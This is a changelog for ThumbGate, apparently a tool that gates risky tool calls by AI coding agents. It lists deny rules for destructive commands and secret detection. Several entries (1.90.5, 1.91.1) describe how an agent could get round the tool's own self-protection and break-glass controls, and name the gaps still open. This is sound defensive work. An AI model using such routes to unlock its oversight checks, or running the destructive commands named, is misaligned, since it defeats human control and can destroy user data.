- 5165137: New /learn/what-is-thumbgate answer page from the Profound AEO report (defines ThumbGate, says it is not a thumbnail tool, answers the warning-first, rewording, host-bypass and free-tier questions) plus Organization alternateName and disambiguatingDescription on the homepage.

## 1.94.3

### Patch Changes

- 4c87211: When a lesson comes up a second time and nothing blocks it, ThumbGate now writes a block proposal (the exact gate and the one command that turns it on) for the person's yes, and says what it still needs when the lesson names no command or tool call. It never creates the block itself.
- c886983: Lessons shown before a task now match what the person asks, not what they pasted: pasted blocks, code fences, quoted lines and links are ignored, a word most stored lessons contain counts for less, capture-path tags no longer count as a topic, and a lesson that matches far less than the best match is left out.
- ec34e11: A thumb captured through the MCP tool is now labelled the same way the CLI labels it: an agent's thumb is stored as automated with an agent actor and identity, the person's own hook-tagged thumb as human, so the person's thumb count is no longer off in either direction.
- 6db0316: Every thumb now records the session id and the reply id it is about (hook, CLI, MCP and history sync), so nobody has to match a thumb to a reply by time.
- 45d34b9: A thumb is now written once across the logs: capture skips a thumb another log already holds, and the read path removes duplicates the logs already contain, so counters no longer double count.

## 1.94.2

### Patch Changes

- 142f088: Live AER-1 receipts can now name the agent that made the call. When the hook has a session id, `THUMBGATE_AGENT_ID` or a `THUMBGATE_WORKLOAD_GRANT` JWT, the receipt pairing carries an unverified `agent_identity` (ids plus the grant's issuer, subject, id and expiry). The grant itself is never stored.
- 158f70b: Mark who gave a thumb. A thumb an agent logs with `thumbgate capture` (a shell with no terminal, or an agent runtime marker) is now stored as an agent row (`actor: agent`, `reviewOrigin: automated`, with its unverified agent identity) instead of looking like the person's own, and the capture output and `capture --summary` show the source. An agent logging the same sign in the same project within 10 minutes of the person's own thumb is not stored again, so one event is not counted twice. Also list `scripts/capture-budget.js` in the npm package files, which the hook time budget needs. Field report, 9 Dec 2026.
- fa74b10: One-click checkout no longer sends buyers back to the page with "Your connection changed". The checkout click token is no longer tied to the IP address that fetched it, so IPv4/IPv6 and wifi/cellular switches between the click and the Stripe redirect no longer refuse the click. Browser-class user agent, single use, 2-minute expiry, per-IP burst limit and the site ceiling all still apply.
- 997c30c: Keep the UserPromptSubmit capture hook under the host's 30 s limit. `hook-auto-capture` now runs under a time budget (`THUMBGATE_CAPTURE_BUDGET_MS`, default 8 s): a slow capture on a large store answers in time, logs a TIMEOUT line that `doctor` counts, and keeps running in the background to finish saving the thumb. On a synthetic 9-log store of 50 MB each it took 15 s before and 8 s now; at 200 MB each, 64 s before and about 8 s now. Field report, 9 Dec 2026.
- b28efe6: Add the known-footguns rule pack: extra deny gates for `+refspec` force pushes, `aws s3 sync --delete`, destructive aws-cli resource deletes, `terraform apply -auto-approve` and migration wipes, each proven by tests/rule-packs.test.js.
- 871b573: Add og:image and twitter:image to every public page that lacked them, so social link cards (LinkedIn via Metricool) stop scraping the SVG header logo.
- 000e7f9: Remove every claim of a "ThumbGate Desktop" Mac app. ThumbGate is a CLI plus hooks for coding agents. The artifact adapter, its learn page, the learn index card and the sitemap entry are gone. A partner introduction repeated the claim to a third party. The read-only `thumbgate desktop-snapshot` command stays.

## 1.94.1

### Patch Changes

- 0d7c1de: Added a regression test that the real hook denies terraform destroy, a recursive bucket delete, a namespace delete and an encoded home delete by default, and allows their read-only forms.
- 79146cc: The daily digest now lists held steps that still need a person (a thumbs-down pause) with the one command that clears them, so a team reading the digest sees what is waiting on approval, not just what was blocked.
- bea5294: `doctor` now counts the TIMEOUT lines already in blocks.log when it reports hook checks that ran out of time, so it no longer says none ran out of time while the log shows hundreds.
- daea26c: The Goldfish label audit now also fingerprints the engine baseline, so accepting new engine verdicts forces a fresh independent audit.
- 73d0a20: Record a triage disposition for each Goldfish label-audit disagreement and fail tests when a new one has none.
- 8673135: Add a Goldfish label audit for the gate golden set: a fresh reviewer labels every golden command blind, and the engine baseline is scored against it (eval:blind-labels). The recorded audit must match the golden set or the test fails.
- 163d16e: Second-family Goldfish: smaller batches, larger token budget, line-format fallback and a diagnostic when a model reply yields no labels.
- 82ea15f: Add a second-model-family Goldfish for the gate golden set: free Nemotron labels the blind packet weekly and reports cross-family agreement (eval:second-family).
- e51bc98: The lesson-budget sweep now fails when any planted lesson is missing from the default lesson slots, not only when the plateau moves.
- bcd0bc9: Add `npm run eval:lesson-budget`, a deterministic sweep of lessons-per-action (recall@k) that checks the default of 5 lesson slots sits at the recall plateau.
- 26b3235: Make the per-prompt lesson hook read large lesson stores in linear time. Attribution is built once per file instead of once per row, so a 5,000-lesson store drops from about 3.8 s to about 0.17 s per prompt with the same lessons selected.
- a349aad: The MCP server now deletes the per-session lock files of processes that no longer exist when it starts, so they stop piling up (a field report counted 240).
- b210691: Installs under the free learned-rule cap now hear the Pro line once ThumbGate has stopped two risky tool calls on the machine, and it leads with that count. Before, only installs with more than three learned rules ever saw it, so most people who hit a block never saw an upgrade path.

## 1.94.0

### Minor Changes

- a394993: Add an opt-in live AER-1 emitter to the PreToolUse hook (`THUMBGATE_AER1_EMIT=1`): every gate verdict is recorded in the signed ledger and as an AER-1 receipt. Includes a real five-call live chain and a standalone checker in `docs/receipts/`.
- 3e77058: Add `thumbgate receipts aer1` to export gate decisions (allow, warn, deny) as AER-1 receipts (draft-zambo-aer1-26), with a core-tier `--verify`, a conformance test against the published corpus, and a worked pairing example in `docs/receipts/aer1.md`.
- 2db195a: `thumbgate scorecard` has a tenth bar: repeats per 100 lessons shown. It is met only under 10 per 100 and not rising against the month before, so "do the lessons help?" is a number you can read instead of a feeling. Bar 1 (repeat rate) goes from 25 to 20 points to make room; the scorecard method is now 1.2.0.
- b19b25c: Team is now self-serve: $24 per user per month, pick a seat count (two minimum) at checkout, no request-only pilot gate. The pricing page sells it directly and the Team page shows the owner audit log.

### Patch Changes

- 4169ac4: AER-1 receipts now restate the schema version and provenance class inside the signed committed bytes, so chains verify under checkers that require both there (Zambo kit checks 9a/9c) as well as under draft-zambo-aer1-26 as written. The standalone verifier still accepts earlier chains.
- 44f343b: Harden the standalone AER-1 verifier: authenticate every ledger entry, reject duplicated receipts and uncovered ledger entries, and bind all committed observation fields to the signed entry.
- 3a0bf41: Homepage hero now shows the thumbs-down flow as three plain steps (agent about to wipe prod, your thumbs-down with a reason, the next attempt flagged with your note) and has even spacing. The raw hook output moved to the coverage section.
- 546b60c: Lessons fit the task and read the right way. A thumbs-up memory (a SUCCESS entry tagged positive) is shown as "Keep doing" instead of "Avoid", in the prompt reminder and in `thumbgate brief`. A lesson no longer matches a prompt only because both mention ThumbGate, and prompt words match whole words ("log" no longer matches "login"). A conversation with no assistant text no longer produces an "Assistant did: (nothing)" lesson.
- 4135a9a: A 👍 never creates, offers or counts toward a permission. Only an exact shell command can be learned as pre-approved (and only when the person turned faster approvals on), never a whole tool such as a tab close or a file write, and never a thumb given to a reply. A 👍 on a reply is now filed under the reply, not under the tool call that ran before it.
- a58b943: Fewer off-topic lessons at the top of a prompt. A lesson with no matching tag now needs three words' worth of overlap with the prompt (three ordinary words, or one long identifier plus one more) instead of two ordinary words such as "review" and "ready".
- 140a1d9: The read-only exemptions added for plain `curl` GETs and read-named npm scripts are stricter: a line break, a clustered or attached curl option (`-fsSLo file`, `-dsecret=1`, `-XPOST`) or a config file no longer counts as a plain read.
- f12b168: Harmless read-only checks are no longer denied through an unrelated lesson. A plain `curl` GET (a sign-in check) and read-named npm scripts (`stats`, `status`, `doctor`, `test`) are not treated as high-risk, and ordinary hyphenated words such as "sign-in" or "read-only" no longer match a lesson on their own: they need a second shared word, like any other plain word.
- 55192f4: The hosted server creates the $24 Team seat price at start, and the Team confirmation page describes Team instead of Pro.

## 1.93.1

### Patch Changes

- 9c1954c: Declare npm dual-use content (`contentPolicy.class` and a `DISCLOSURE` file) so npm's publish-time scanner reviews the secret-detection patterns and attack-pattern gates as the safety tooling they are, and scan the tarball before every publish.

## 1.93.0

### Minor Changes

- 1e7d4ba: Hook checks no longer slow down as ~/.thumbgate grows: they read only the end of each log, the learned policy retrains on a bounded window, and a gate's own condition is checked before an executable is hashed. New `thumbgate compact` archives the old part of oversized logs (nothing is deleted) and runs in the background once a store passes 256 MiB. `thumbgate doctor` and `feedback_stats` now show how many hook checks ran out of time and were allowed.

### Patch Changes

- 1bc2550: Pricing, guide, README, llm-context and product facts now say team-shared rules are live for a team owner on a Team plan or a 14-day pilot, with an owner-only audit history. Self-serve team checkout is still listed as not shipped.

## 1.92.1

### Patch Changes

- 7517b47: A plan change never deletes learned rules. Free now stores every rule it learns (it used to rotate the oldest out past 10) and enforces the first 3; upgrading to Pro enforces all of them again with nothing to relearn. The file keeps a safety bound of 200 rules, and stale rules still expire after the rule TTL.
- dc141ba: Five measured bars from the 8 Dec 2026 field report now gate npm publish: secret-guard precision and recall on a labelled set, approval rate from a person's thumbs only (with the guessed count reported), repeat rate per lesson, ThumbGate's own tokens per scripted session, and the running MCP server version equal to the packaged one.
- da9e0b9: The secret guard no longer hard-denies harmless local calls. A look-alike match ("Likely secret assignment") inside a call that only reads or edits local files (grep, sed, cat, and an in-place `sed -i` substitution with no `e` or `w` flag) now warns like a local read does; a camelCase, PascalCase or SCREAMING_SNAKE identifier value is a name, not a secret; and a denied look-alike now says how to reword the call instead of a bare "no override". Real key formats, uploads, redirects, heredocs and anything that reaches the network stay denied. Field report, 8 Dec 2026.
- 0f75250: Reminders and lessons are now shown once per session even when the host sends no session id. The warn and lesson budgets did nothing without an id, so such hosts got every warning on every tool call. ThumbGate now takes the id from the payload, then the host's env, then the folder (one session until 30 minutes of silence). A scripted 40-call session is a release gate on ThumbGate's own tokens. Field report, 8 Dec 2026.

  The risk model now flags a tag as high risk only when it is clearly riskier than the user's own average, so a user who thumbs-down most things no longer sees every action marked high risk (14 of 14 anti-babysitting lessons in the field report). A one-line note says when the history is too uniform to flag anything.

## 1.92.0

### Minor Changes

- a9b6764: Doctor, `feedback_stats` and `self-update` now list every ThumbGate copy on the machine (the CLI on PATH, other CLIs, the global npm install, the hook runtime, pinned hooks, the MCP server that last started) and say when they run mixed versions. The MCP server records its own version at start so an agent can answer which copy is serving. Field report, 8 Dec 2026: CLI 1.90.8, global 1.90.4, latest 1.91.0, server version unknown.
- abe287c: Team-shared rules. An owner on a Team plan or an operator-granted pilot creates a team (`thumbgate team create`), invites teammates with a single-use code, and shares learned rules (warn or deny) with `thumbgate team push --gate=<id>` or `--all`. Teammates' machines pull them into their own learned rules at session start or on any prompt, at most every 10 minutes, and edits and removals propagate. A rule that carries a secret is refused. Overrides of a team rule are reported, and the owner reads who added, changed, removed or overrode a rule with `thumbgate team audit` or at https://thumbgate.ai/team. Each team is isolated server-side and team tokens cannot touch the dashboard store.

## 1.91.2

### Patch Changes

- 737ea75: Quickstart no longer says the agent "cannot repeat this mistake" or that rules sync across machines or a team (neither is shipped); it prints the rule's saved mode and the product-facts warn/deny wording. The walkthrough is tagged as a demo (`demo_done`) and no longer counts as a first block. The activation funnel now splits demo done, hook verified, real warn, real deny and returned on a later day. The Pro line shows only once learned rules pass the Free cap ("You have N useful checks; Free keeps 3 active"), not after a free built-in block. A drift test fails when CLI claims differ from product-facts.
- 9256999: The PreToolUse hook now checks MCP tool-call arguments against the tool's inputSchema before the safety and learned-rule layers. It covers ThumbGate's own tools and any server listed in the optional THUMBGATE_MCP_SCHEMA_CACHE file, and skips silently otherwise. Mismatches warn with [GATE:schema]; with THUMBGATE_STRICT_ENFORCEMENT=1 they deny.

## 1.91.1

### Patch Changes

- f96aafa: CLI telemetry now records which coding agent runs the command (claude-code, cursor, codex, other). The activation funnel reports installs and first real gate fires per agent, so the lowest first-trigger agent can be named each day.
- bf60eb8: `/v1/metrics/real` activation funnel now reports activated installs that return 24 hours or more after their first gate fire and activated installs that viewed Pro pricing, so activation quality is measured, not just activation count.
- f563002: Homepage and pricing JSON-LD now list the Free, Pro monthly and Pro yearly offers (prices match the visible page text), the Organization entity gains a description and npm link, and the Datadog observability post gets BlogPosting markup.
- 94fbd18: AI-assistant attribution: thumbgate.ai now detects visits that start from ChatGPT, Perplexity, Claude, Gemini and similar answers (referrer or utm_source), fires ai_agent_click, view_pricing and click_pro_cta, remembers the first AI touch for 30 days when the visitor accepts analytics, asks an optional one-tap "how did you hear" after purchase, and sends a server-side GA4 purchase when THUMBGATE_GA_API_SECRET is set. /v1/metrics/real reports an AI funnel as a floor (confirmed) and a ceiling (self-reported). GPC, DNT and THUMBGATE_NO_TELEMETRY are respected.
- 50f4ce0: The AI attribution headline on /v1/metrics/real is now capped at the Stripe-reconciled paid orders for the window, so a test checkout in telemetry cannot show up as AI revenue.
- 18bb89d: Fix the learn-page e2e test to use the canonical host now that the Railway host redirects marketing pages.
- 2f7ee3a: /v1/metrics/real installVersions now reports active installs within two minor versions of the current release, because releases ship many times a day and "on the exact current version" reads near zero by construction.
- f56eda1: Every MCP tool ThumbGate advertises now follows the MCP tools spec: closed inputSchema (additionalProperties:false), a description on every property, explicit readOnly/destructive/idempotent/openWorld hints, and an object outputSchema backed by structuredContent. A test fails if a tool regresses.
- 2bc356c: The HTTP MCP endpoint now validates the Origin header as the Streamable HTTP spec requires: a present but unlisted Origin gets 403 (listed: the site's own origin, claude.ai, claude.com, chatgpt.com, chat.openai.com, loopback, and THUMBGATE_MCP_ALLOWED_ORIGINS). When the API server is bound to loopback, a foreign Host header also gets 403, which closes DNS rebinding. Requests without an Origin header, which is every non-browser client, are unchanged.
- f422dc8: Homepage hero leads with the outcome ("Thumbs-down a bad command once. Next time it's flagged before it runs.") and moves the technical frame (local PreToolUse firewall) into the lede.
- 2f7ee3a: /v1/metrics/real now reports a `paidPath` block per window: first block, Pro checkout started, paid orders and the conversion rates between them, all counted server-side so they do not depend on opt-in CLI pings. The pilot page invites teams that have already seen a block to make their one repeated mistake the pilot's first workflow gate.
- 1063602: `npx thumbgate quickstart` run without a terminal (how coding agents run it) now shows a one-line demo block on a temporary rule instead of only printing a hint. Nothing is written to the project and the demo is not counted as activation.
- f563002: The old Railway host now 301-redirects page loads to thumbgate.ai (health check and API paths are still served), so AI search stops citing the duplicate host.
- 2adf6b9: The request-only team pilot now sits beside Pro on the pricing page, the home page and the three Claude Code disaster learn pages. A free install in a repo with a CODEOWNERS file sees the pilot link in the 4th-rule upgrade line. `/v1/metrics/real` paidPath counts pilot link clicks, kickoff-call clicks by source and pilot form requests by source. Two tested rule packs (starter and database safety) are added under `distribution/rule-packs/`.
- 0b775c0: `thumbgate stats` now opens with one line built from files already on disk: "This week: X blocked, Y rules created from your thumbs-downs." It prints nothing in a week with no blocks and no new rules.

## 1.91.0

### Minor Changes

- bf55640: Add `thumbgate crypto-inventory --enable`, an off-by-default, report-only scan for quantum-vulnerable crypto (RSA, ECDSA, ECDH, hard-coded primes and curves, TLS pinning lists). One line per finding with file, primitive, risk and post-quantum replacement; findings land in the same audit trail as gate decisions.

### Patch Changes

- ab1f3f2: Cursor hooks run the gates engine with the same lighter options as Claude Code, the Cursor MCP check budget is 5 s instead of 2.5 s, and plain shell reads in Cursor skip the child process (fewer fail-open timeouts).
- 3f128a4: Override path fixes from the Dec 2026 admin-override research: hard-block refusals tell the agent to stop and give the person the branch, the expected remote SHA and why, and the person runs it in their own terminal. The docs, skill and refusal no longer suggest `--force-with-lease` (the default gate denies it). `unblock holds` is refused for an agent caller and the docs say a thumbs-down hold is the person's to release. An unreadable `--ttl` is an error instead of a silent 1h. An expired override is swept and its re-lock is written to the audit log. The dashboard says when a project has no thumbs while other projects do.
- 2f5b7ce: `thumbgate init` now ends by pointing to `npx thumbgate quickstart`, the 60-second walkthrough that shows a live block, ahead of the doctor and self-test steps. In the last 7 days only 11 of 40 installs reached a first block.

## 1.90.8

### Patch Changes

- 6f31f95: The secret scanner no longer blocks `name=not-a-real-value-here` style assignments: a lowercase value made of stand-in words (example, placeholder, dummy, redacted, changeme, or two of your/not/here/real/fake/sample) is documentation. Passphrases, random strings and mixed-case values are still blocked.
- 09484fe: Advisory spend-checkpoint library and CLI, not wired into any gate.
- 81be0a9: Status line says "needs review lately" when the review list comes from the recent tail of the block log, so it no longer disagrees with the full `thumbgate effect` report.

## 1.90.7

### Patch Changes

- 84c3c7c: Docs: README and positioning note on verifiable agent output.
- 67d92df: Slack relay can mention agents that ignore app-written mentions (Dot) as the person, via an optional user token.
- 253f687: Slack relay now answers human messages that carry a file attachment.
- 9070ccc: The status line reads only the last 1 MB of the block log to stay fast, so its bypass rate could disagree with `thumbgate effect` (3 of 73 vs 10 of 740 on a 10 MB log). When it cut the log, the line now says "of recent N blocks".

## 1.90.6

### Patch Changes

- 4c10eb4: `thumbgate effect` now says which blocking gates may cost more than they save. A gate with fewer than 5 blocks is called an early signal with no verdict. Past that, a gate that is overridden more often than its break-even rate (50% when a wrong allow and a wrong block cost the same) is flagged for review. Report only: no gate changes behavior.
- 4bc9f00: `llms.txt` now leads with the same line as the site ("Your agent shouldn't need the same correction twice.") and drops the "self-improving firewall" and Hermes store-story copy, so AI search engines read one description instead of four.
- 9be3d81: `paidOrders` on `GET /v1/metrics/real` now counts from one listing of completed Stripe Checkout sessions (buyer address and livemode come with each session) instead of the per-charge reconciliation that timed out in production, so the figure can be `complete: true`. One-time pack checkouts are counted, trials and 100%-off sessions are not, and refunds are not subtracted.
- aaeaeba: `GET /v1/metrics/real` now includes `paidOrders` (`allTime`, `last30Days`, `last7Days`): a count of Stripe-verified paid orders from the owner revenue ledger. Owner, test, refunded and duplicate payments are excluded, and the response carries no amounts, emails or ids.
- bad457a: Status line numbers now say what they count. A lesson counts as repeated only when a later thumbs-down shares its topic within 7 days, and one thumbs-down credits one showing per lesson (it used to mark every earlier showing, however old, so a corporate Mac read 76.7%). The line names the top repeat topics and the most-bypassed gates, shows thumbs ThumbGate inferred apart from yours, and labels the "not counted" figure as auto-recorded rows that are not thumbs.

  The inline-interpreter secret check no longer fires on a secret-named variable that is only unset (`env -u NAME`) or on a curl outside the inline program; a secret named or piped into the program is still blocked. Gates bypassed 3+ times, half of the time or more, are listed as needing review on the status line.

## 1.90.5

### Patch Changes

- 5b52a8a: Close the one-call self-unlock of ThumbGate's own protection files. Approvals now record who made them: only the person's chat `approve <file>` (read from the hook's stdin payload, no longer from prompt environment variables) and break glass can lift the self-protect floor. The `approve_protected_action` MCP tool and `POST /v1/gates/protected-approval` still record approvals for ordinary protected files, but those approvals do not unlock gate config, learned-rule stores, hook scripts or agent settings. `satisfy_gate` can no longer set the break-glass condition, `governance-state*.json` joins the protected files, a person approval no longer covers a shell command that writes a floor file, and the export tools refuse output paths that are gate config or learned-rule files. An agent that runs arbitrary code in your user account, and `thumbgate break-glass` run from a shell, are not covered by this change.
- 52ee76e: Break glass is now the person's to open. Type `break glass: <reason>` in Claude Code chat (read from the prompt hook's JSON payload, never from raw text or environment variables) or run `npx thumbgate break-glass` in your own terminal; the command now refuses a caller that has no terminal or runs inside an agent runtime. The self-protect floor also refuses an agent's Bash call that runs `thumbgate break-glass`, `breakglass`, `hook-auto-capture` or `cursor-prompt` in the common shell forms (wrappers, package runners, `bash -c`, path-prefixed binaries), a child `claude -p "break glass: ..."` call, or an interpreter one-liner that calls `breakGlassEmergency(`. This closes the shell-run break-glass route that the previous release left open. It does not stop an agent that writes and runs its own script as your OS user; that needs a grant store the agent cannot write.
- 5bee8a9: Make the reworded-command claim match the real behavior on every surface: the next identical command and some rewordings are flagged (14 of 20 in the repeat-mistake benchmark, as warnings), and others get through. The coverage table caption now says which npm version its rows were last checked against.

## 1.90.4

### Patch Changes

- 9a8779a: The local dashboard opened by the statusline now reads the whole account store, so the all-projects page shows a card for every project instead of only the folder it was launched from. When no project has a git remote, folder-named projects with activity get cards too, and an empty account says so.

## 1.90.3

### Patch Changes

- acf5135: The local server started on "localhost" now answers on both 127.0.0.1 and ::1, so a bookmarked http://127.0.0.1:3456/dashboard keeps loading after an update.

## 1.90.2

### Patch Changes

- 2f157bb: Fix four field-report bugs: thumbs-down warnings no longer claim a call is held when it runs; probe-storm ignores ThumbGate's own advisories and read-only calls; lessons are not attached to read-only commands and health-check reads with a harmless header are not egress; a person's feedback is never pruned by the contradiction check. Adds a field-report replay suite that is a required check before npm publish.

## 1.90.1

### Patch Changes

- 10b92c4: Local dashboard: project cards show a tidy stat grid with long names truncated, hide empty projects, skip zero-valued tiles, and the marketing banner is gone.

## 1.90.0

### Minor Changes

- e888495: The audit log is now a hash chain: every new line in audit-trail.jsonl carries prevHash and entryHash. `thumbgate audit-verify` re-walks it and exits 1 if a line was edited, deleted, inserted or reordered. Honest limits: truncating the end of the file, or rewriting the whole file with a fresh valid chain, is not detected. Lines written before this version are skipped as legacy.

### Patch Changes

- 1db039e: Add a learn page that maps the principles in Anthropic's Zero Trust for AI Agents guide to what ThumbGate does today: covered, partial or not covered, with the source file for each claim. It says which chapters were read and implies no endorsement.
- 26c0d16: The tool-result scan (web fetch, web search and MCP results) now also warns when a result holds credential-looking values. Warn only: the result is not rewritten, the log records the tool and the kinds of secret and never the values, and `THUMBGATE_SECRET_SCAN=0` turns it off. Bash, Read and other local tool results are not covered by this hook.

## 1.89.0

### Minor Changes

- 9ff9f37: `npx thumbgate blocks --notify` posts new blocks once to an incoming webhook (`THUMBGATE_BLOCK_WEBHOOK`: Slack, Discord, Teams or any https URL), so a team hears about a block without opening a report. It sends gate ids, tool names, counts and open or closed only, never the command; `--dry-run` shows the message and sends nothing.

### Patch Changes

- 8fd7d07: The hosted dashboard now counts the same thumbs as the status line. The device stamps its own verdict (the one counter) on each pushed row, so legacy MCP captures the machine counts are no longer dropped from the account. The status line, `thumbgate stats`, the MCP `feedback_stats` tool and the dashboard name their scope the same way (this project, this machine, account) and print what was left out.
- 32e4314: Hook timeout no longer blocks ordinary edits: the product name is not treated as agent config, the default time budget is 4000 ms, and a config-touching call that times out passes the hard-block floor with a loud warning. Strict mode still denies; secret, catastrophic and self-protect blocks stay hard denies.
- ea0d12d: New learn page: where a pre-action check fits in the 13-step agent-building plan Anthropic published (acceptance criteria, shadow mode, regression evals), and what ThumbGate does not cover.

## 1.88.0

### Minor Changes

- 085ffa6: Every refusal ends with one `thumbgate-hold:` JSON line (reason, matched text, whether the agent can clear it, safe next step, human approve line). `thumbgate holds --json` lists held steps and `thumbgate holds wait <id>` marks one waiting so the agent finishes other work.
- c828cc5: A thumbs-up now says what it changed: it releases held steps, pre-approves the same safe action next time (opt-in `auto-approve on`, never for rm, force-push, publish or secret actions), or says why it is stored as a lesson only. Each effect is logged; `thumbgate auto-approve effects` and the recap show them.

### Patch Changes

- 4c07370: Hard-block messages now say why the command is refused and what to do instead (force push, rm -rf, and the self-protect gates for config, env, hooks and kill). A new contract test fails if a default hard block ships without both.
- 6f91c17: `thumbgate capture --feedback=down` now attaches the last command the hook recorded (or `--command`), so a CLI thumbs-down builds a gate that matches the command instead of the typed words.
- bdef9d2: Correct the dejavu-gates comparison: the failure learner is on main but not in npm 1.86.0.
- 332915e: Funnel install-version summary now also reports installs that have the silent updater (1.73.0+) and, of installs seen in the last 7 days, how many run the current release, so "0 on current" is not read as "updates are broken".
- 5b49d6a: Make the homepage line that says what Pro adds ("Free remembers 3 lessons. Pro remembers all of them.") larger and easier to read, following Orion's session-replay review. No copy change.
- 40da2f0: Pricing page: a Free card now sits above the Pro card, so the two plans are side by side with the Free vs Pro table below.
- afb97d3: `thumbgate effect --receipts` now names the correction that came back most often as "Fix first", so you fix the most common mistake before the most recent one.
- 884b9fe: Site audit round two: Free and Pro now sit side by side on the homepage, with the rule states (saved, active and warns, active and denies, inactive at plan limit) spelled out under the coverage table. The Stop-hook section became one line. Install and onboarding pages share the homepage header, logo and green action color. Code text is at least 14px and FAQ toggles point at their answers. Google Analytics now starts with analytics storage denied for every visitor and turns granted only after Accept on the banner; the privacy page says so.

## 1.87.0

### Minor Changes

- b7604c4: Learn from commands that keep failing, with no thumbs needed. `scripts/failure-signature.js` gives a shell command a stable signature (wrappers unwrapped, chains split, directories, numbers and hashes dropped, inline code fingerprinted, generic and diagnostic commands flagged) and `invokesProgram()` matches the program a command runs, so `cat ./deploy.sh` no longer looks like `bash ./deploy.sh`. `scripts/observed-failure-learner.js` counts failures across sessions and, after 3 failures in 2 sessions, adds a reminder beside the error the next time the same command fails (advice only, never a block by default). A gate heals after 3 successes, retires once taught, demotes when it keeps failing after the gate, and expires after 60 days. `THUMBGATE_OBSERVED_FAILURES=off` turns it off. The pre-tool step (`evaluate()`, a firmer note on a same-session retry, the `# thumbgate:proceed` override and the opt-in deny) is built and tested but not connected to the PreToolUse hook yet.

### Patch Changes

- 0178b51: Add an honest /compare/dejavu-gates page: what dejavu-gates does (read from its own npm package), where it is ahead on learning from failures, and where ThumbGate's thumbs-down signal differs.
- f37e15a: Add `thumbgate freehand-gate` and `thumbgate init --agent freehand`: ThumbGate's denials (catastrophic commands, secrets, held actions) as a `pre_bash` hook for the Freehand agent harness. Warnings are not shown in Freehand, and ThumbGate is not affiliated with Microsoft.
- 4797128: The host enforcement matrix now reports what the fail-mode probes see today: Claude Code's gate-check denies a call it cannot read, and Cursor's plugin hook allows a harmless command when ThumbGate does not answer in its time budget while still denying catastrophic ones. The page, README block and docs/host-compatibility.md were regenerated, and the notes under each row follow the probe result instead of fixed text.
- ab476f4: Add a learn page for people building on the Claude Agent SDK or Mastra: how the two adapters put a rule check in front of every tool call, what they do not do, and how they sit next to human approval.
- aaea8f5: `thumbgate recap` now shows rule stability: for each gate, whether it held or was overridden across the last 5 sessions it fired in, labelled stable, mostly-stable, noisy or too-early, so you can see a rule is steady before promoting a warn to a hold. Reporting only; no gate behavior changes.
- 028c0fe: Ship scripts/git-hook-installer.js, which the plugin hooks load through cloud-setup, and keep the package-size ceilings and landing-page test in step with main.
- 6139e6b: Site audit P0 fixes: the hero no longer promises that reworded commands are caught, the homepage and the in-browser tester show one install command, the tester runs the sample when the box is empty and its summary counts "warned" once, the coverage caption no longer pins a stale npm version, the final Get Pro button matches the nav buy button, the footer drops the doubled "Listed on" and the garbled dashboard link, "launch list" becomes "release notes", and the /demo lede stops promising a mistake never repeats.
- 0e2b063: Site audit P0 round two: the coverage table now says a command you thumbed down gets a Warning by default and is Denied in strict mode (matching the pricing and demo pages and the gate code), the homepage describes the uninstall command that shipped (with a plain list of what init changes), the install page drops marketplace-submission notes, the Team pilot link and the tester placeholder meet 4.5:1 contrast, and the hero's "Watch it block rm -rf" waits for the tester to load before running the sample.
- eb332e8: Homepage: add a "Auto mode guesses. ThumbGate remembers." block next to the tester (learned from your corrections, same answer every time, plain files you own, and what it does not replace), and turn the Stop-hook heading into a plain line so the page keeps eight sections.

## 1.86.0

### Minor Changes

- 119f4df: `thumbgate effect --receipts` lists each thumbs-down correction from the last 30 days and says whether it came back (a later thumbs-down named the same mistake), had no repeat yet after its lesson was shown again, or could not be matched. `thumbgate blocks` and `recap` now report quick overrides: blocks overridden within 10 seconds, with the median. The log does not say whether a person or the agent overrode, so both are signals to look at, not proof.
- 85ab34d: Add `thumbgate forget <id|text>`: forget a lesson and everything built on it (thumbs, memory records, lesson database rows, lesson wiki entries and the exported skill). Dry run by default; `--apply` needs an interactive terminal and a typed confirmation, and leaves a tombstone of hashed ids only. Idea from Axel Labs Mynd.
- 380cf35: `thumbgate recap` now ends its counts with an "immune balance" line: thumbs-down seen, blocks that held, and false blocks, with a plain read of over-blocking, weak response or balanced. It is an analogy over numbers the recap already had, and the thresholds are printed so you can recompute the verdict.
- ae8dd77: `thumbgate recap` now shows how many of the commits in the window were reverts, counted from commit subjects that start with "Revert". It reports the count only, with no claim about cause.

### Patch Changes

- cc3a126: Add an optional capture-only API key (`THUMBGATE_CAPTURE_KEY`, 24+ characters) that opens only `POST /v1/feedback/capture`, so a hosted relay such as the Slack thumbs function can record feedback without holding the admin key.
- b467015: Homepage hero now reads "Your agent shouldn't need the same correction twice" and says ThumbGate enforces the corrections Claude's memory remembers. It claims reworded matches are checked, backed by the 14 of 20 benchmark result.
- e93f442: `npm run bench:hooks -- --receipt=<dir>` writes a hook-latency proof packet (the exact calls, first/p50/p95/max for every figure, SHA256SUMS), and `--verify=<dir>` re-checks it. Idea from the Axel Labs run receipts.
- ae4a1b6: Pilot page: add a plain "probably not for you if" section and soften the footer to say catastrophic actions are refused and others are flagged.
- 5357813: Fix `npm run revenue:truth` falling back to local data and blaming a stale operator key: the hosted billing summary (about 32s for lifetime) now has a 45s timeout instead of 15s.
- f1109a7: Add opt-in Slack 👍/👎 buttons under gate alerts (`THUMBGATE_SLACK_FEEDBACK_BUTTONS=1`), so a click on an alert records feedback through the Slack thumbs function. The Slack thumbs function now answers Slack at once and finishes the capture in the background, because Slack drops a click that is not answered within 3 seconds and the capture call took about 5.
- a661858: Soften the homepage lede: ThumbGate "checks" a corrected command and flags most rewordings, instead of "enforces ... even reworded". A learned rule warns by default.
- 9f2aaaa: Hosted dashboard sync: the hook-run `sync auto` no longer reads the `.thumbgate` store of whatever folder it starts in. Only a manual `sync push` or `sync login` includes the current project's store, so employer or client repos are never uploaded by a background run.
- e4e0b02: Keep the ChatGPT adapter's OpenAPI copy in sync with the new `reason` field on feedback capture, which fixes the adapter proof that blocked the Codex plugin publish.
- 9f2aaaa: Hosted dashboard sync: `thumbgate sync purge` removes every row this account's devices pushed to the hosted dashboard, so a sync that took in the wrong rows can be undone and re-sent clean. Local logs are never touched.
- c5bf659: The silent self-update now counts its one-hour safety wait from the moment npm published a release, not from the moment your machine first noticed it. A machine that checks hours after a release installs it on that check, so installs stay on the newest version without waiting a second hour.
- a760266: Add `thumbgate why-blocked`: explains the newest recorded block as a short, checkable trace (the rule, the exact text it matched and where, whether a separate checker agrees, and the next step), prints a receipt with `--json`, and re-checks a saved receipt with `--verify`. Report only; no gate changes.

## 1.85.0

### Minor Changes

